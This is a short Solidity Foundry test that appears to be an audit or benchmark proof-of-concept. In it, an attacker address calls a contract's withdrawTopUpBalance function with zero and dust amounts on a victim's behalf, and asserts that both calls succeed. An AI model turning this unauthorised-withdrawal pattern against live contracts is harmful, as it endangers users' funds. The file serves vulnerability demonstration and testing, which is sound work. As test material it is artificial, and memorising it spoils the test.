// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9006_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        mockToken.mint(VICTIM, 1000e18);
        vm.startPrank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        vm.startPrank(ATTACKER);
        (bool ok0,) = address(blueprint).call(
            abi.encodeWithSignature("withdrawTopUpBalance(address,uint256,address)", address(mockToken), 0, VICTIM)
        );
        (bool ok1,) = address(blueprint).call(
            abi.encodeWithSignature("withdrawTopUpBalance(address,uint256,address)", address(mockToken), 1, VICTIM)
        );
        vm.stopPrank();

        assertTrue(ok0, "zero-amount withdrawTopUpBalance not callable");
        assertTrue(ok1, "dust withdrawTopUpBalance not callable");
    }
}
